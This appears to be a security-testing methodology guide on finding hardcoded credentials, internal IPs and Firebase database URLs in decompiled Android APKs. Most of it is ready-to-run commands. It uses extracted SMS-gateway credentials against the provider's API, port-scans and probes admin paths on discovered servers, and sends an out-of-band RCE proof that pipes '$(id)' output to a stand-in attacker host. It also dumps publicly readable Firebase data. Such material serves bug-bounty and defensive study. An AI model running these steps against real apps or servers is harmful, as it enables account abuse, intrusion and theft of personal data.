# APK Hardcoded Secrets and Exposed Endpoint Discovery

## Overview

Android APKs routinely embed plaintext credentials, internal IPs, API endpoints, cloud DB URLs in source code. Decompiling with jadx/apktool/MobSF exposes these — enabling access to third-party service accounts, internal infrastructure, unauthenticated APIs. Obfuscation doesn't help: string literals survive ProGuard/R8.

## Indicators

- Constants files (`Constant.java`, `Global.java`, `Config.java`, `BuildConfig.java`) in decompiled source
- MobSF "Hardcoded Sensitive Information" section flags
- Non-HTTPS endpoints (`http://`) in decompiled code
- RFC 1918 or public IP literals in production app source
- Firebase/cloud DB URLs in source or `google-services.json`
- Third-party service names (`twilio`, `nexmo`, `stripe`, `aws`) adjacent to string literals

---

## Variant 1: Hardcoded Third-Party API Credentials

### Exploitation Methodology

1. Obtain APK:
   ```bash
   adb pull /data/app/com.target.app-<hash>/base.apk
   ```

2. Decompile:
   ```bash
   # Option A: apktool (smali output)
   apktool d target.apk -o decompiled/

   # Option B: jadx (recommended — directly outputs Java source)
   jadx -d output/ target.apk
   ```

3. Search decompiled source:
   ```bash
   # Broad credential search
   grep -ri "password\|api_key\|secret\|token\|credential" output/
   grep -ri "username\|api_url\|base_url" output/

   # Third-party service name search
   grep -ri "twilio\|nexmo\|reson8\|plivo\|messagebird\|sendgrid" output/
   grep -ri "aws_access\|aws_secret\|stripe\|paypal" output/

   # Check high-value files first
   find output/ -iname "Constant*.java" -o -iname "Config*.java" \
     -o -iname "BuildConfig.java" | xargs grep -l "String"
   ```

4. Check XML resources and assets:
   ```bash
   grep -ri "api_key\|secret\|password" decompiled/res/values/strings.xml
   grep -ri "api_key\|secret" decompiled/assets/
   ```

5. Use credentials directly against third-party platform:
   ```bash
   # SMS gateway credential abuse — send test message using extracted creds
   curl -X POST "https://sms-api.target-provider.com/v1/messages" \
     -u "extracted_username:extracted_password" \
     -d "to=+15555550100&from=EXTRACTED_SENDER&body=test"
   ```

**Severity: P1 Critical** — full API access including customer PII download, billing abuse, impersonation.

---

## Variant 2: Hardcoded Internal Server IPs → RCE

Development/staging IPs in production APKs expose internal services running unauthenticated admin tooling.

### Exploitation Methodology

1. Extract IPs and internal URLs:
   ```bash
   # Find IP address literals in source
   grep -rn "\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b" output/

   # Find hardcoded HTTP URLs (non-HTTPS = internal usage)
   grep -rn "http://" output/ | grep -v "https"
   ```

2. Port scan and enumerate:
   ```bash
   nmap -sV -p- <DISCOVERED_IP>
   curl -s http://<DISCOVERED_IP>/
   ```

3. Browse for admin tooling:
   ```bash
   curl -s http://<DISCOVERED_IP>/admin/
   curl -s http://<DISCOVERED_IP>/admsystem/
   curl -s http://<DISCOVERED_IP>/tools/cron/html/cron.html
   ```

4. Test for command execution:
   ```bash
   # OOB callback to confirm RCE
   curl http://<attacker-server>/rce-proof?out=$(id)
   ```

5. **Cross-reference against production domains:**
   ```bash
   curl -s https://api.target.example.com/admsystem/
   curl -s https://api.target.example.com/tools/cron/html/cron.html
   ```

**Severity: P1 Critical** — arbitrary OS command execution on internal or production servers.

---

## Variant 3: Firebase Database URL and Unauthenticated API Endpoints

### Exploitation Methodology

1. Search decompiled source for Firebase:
   ```bash
   jadx -d output/ target.apk

   # Find Firebase database URLs
   grep -r "firebaseio.com\|firebase" output/ --include="*.java" --include="*.xml"

   # Find google-services.json (contains projectId, apiKey, databaseURL)
   find output/ -name "google-services.json"

   # Search assets for Firebase config
   grep -r "firebaseio.com\|AIza" decompiled/assets/
   ```

2. Test Firebase database for public access:
   ```bash
   # Append .json to the database root URL
   curl -s "https://<project-id>.firebaseio.com/.json"
   # Non-null response = publicly readable

   # Shallow query to enumerate structure
   curl -s "https://<project-id>.firebaseio.com/.json?shallow=true"

   # Probe common sensitive collection paths
   for path in users accounts profiles orders messages config admin secrets tokens; do
     echo -n "$path: "
     curl -s "https://<project-id>.firebaseio.com/$path.json" | head -c 100
   done
   ```

3. Find and test unauthenticated API endpoints:
   ```bash
   grep -r "http://" output/ --include="*.java" | grep -v https
   curl http://api-server.target.example.com/users
   ```

4. If data returned, scope full exposure:
   ```bash
   curl -s "https://<project-id>.firebaseio.com/.json" > firebase_dump.json
   jq 'keys' firebase_dump.json  # list top-level collections
   ```

**Severity:** P1 Critical (write-enabled or PII-containing); P3 Medium (read-only, non-sensitive).

---

## Key Takeaways

- Published APK = public information; anyone can decompile and extract string literals
- Highest-yield locations: `Constant.java`, `Config.java`, `BuildConfig.java`, `strings.xml`, `assets/`, `google-services.json`
- Escalation chain: hardcoded URL → internal service → unauthenticated admin path → RCE → cross-reference to production
- Firebase check: `<project-id>.firebaseio.com/.json` — `shallow=true` reveals structure without full download
- ProGuard/R8 renames classes but cannot encrypt string literals — creds survive obfuscation
